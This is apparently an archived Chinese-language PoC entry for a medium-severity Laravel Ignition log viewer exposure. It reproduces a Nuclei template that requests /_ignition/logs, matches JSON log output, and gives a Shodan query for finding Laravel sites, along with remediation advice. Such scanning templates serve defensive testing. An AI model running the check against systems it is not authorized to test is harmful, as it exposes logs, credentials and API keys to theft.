---
title: 'laravel-ignition-log-viewer: Laravel Ignition - Log Viewer Information Disclosure'
cve: ''
severity: 中危
type: ''
vendor: laravel
product: laravel-ignition-log-viewer
published: '2026-06-17'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/logs/laravel-ignition-log-viewer.yaml
biupoc_url: https://poc.biu.life/ti/ElcHkPsmZv74bZHWVUqcPPS7inj-ye_8oA09lgmJTfhSIb3_mTw820yDhPb1uzsPkD650vGCeeXzQjPgl8-HuGYjpIbGCTD10MKm1qZwb_gn8QLjh74W6d8
references: []
---

# laravel-ignition-log-viewer: Laravel Ignition - Log Viewer Information Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ElcHkPsmZv74bZHWVUqcPPS7inj-ye_8oA09lgmJTfhSIb3_mTw820yDhPb1uzsPkD650vGCeeXzQjPgl8-HuGYjpIbGCTD10MKm1qZwb_gn8QLjh74W6d8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：laravel-ignition-log-viewer
- **收录日期**：2026-06-17
- **PoC 状态**：Public

## 描述

Laravel Ignition's log viewer endpoint is publicly accessible and exposes application logs. These logs may contain stack traces, SQL queries, environment variables, API keys, user data, and other sensitive information.

## PoC

```yaml
id: laravel-ignition-log-viewer

info:
  name: Laravel Ignition - Log Viewer Information Disclosure
  author: moamenbasel
  severity: medium
  description: |
    Laravel Ignition's log viewer endpoint is publicly accessible and exposes application logs. These logs may contain stack traces, SQL queries, environment variables, API keys, user data, and other sensitive information.
  impact: |
    An attacker can access application logs without authentication, potentially exposing stack traces, database queries, environment variables, API keys, session tokens, user credentials, and internal application paths. This information can be leveraged for further attacks such as credential theft, privilege escalation, or direct system compromise.
  remediation: |
    Disable Ignition in production by setting APP_DEBUG=false. If Ignition must remain enabled, configure it to disable the log viewer endpoint via the ignition config file.
  reference:
    - https://github.com/spatie/laravel-ignition
    - https://laravel.com/docs/10.x/errors#configuration
  metadata:
    verified: true
    max-request: 1
    shodan-query: title:"Laravel"
  tags: laravel,ignition,logs,exposure

http:
  - method: GET
    path:
      - "{{BaseURL}}/_ignition/logs"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '{"log_messages"'
          - 'exception'
        condition: and

      - type: word
        part: content_type
        words:
          - "application/json"

      - type: status
        status:
          - 200
# digest: 4a0a0047304502206600c5f1931936efb623ff440584f65de18eba66d43149248158fb16ee40d5cd022100a806539afd77fc9acaee995ee6f324d92988ecb4b071c6a2db680da90ec0c861:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_laravel-ignition-log-viewer-laravel-ignition-log-viewer-information-disclosure.yaml`](../../pocs/2026/2026_laravel-ignition-log-viewer-laravel-ignition-log-viewer-information-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/logs/laravel-ignition-log-viewer.yaml
- 无
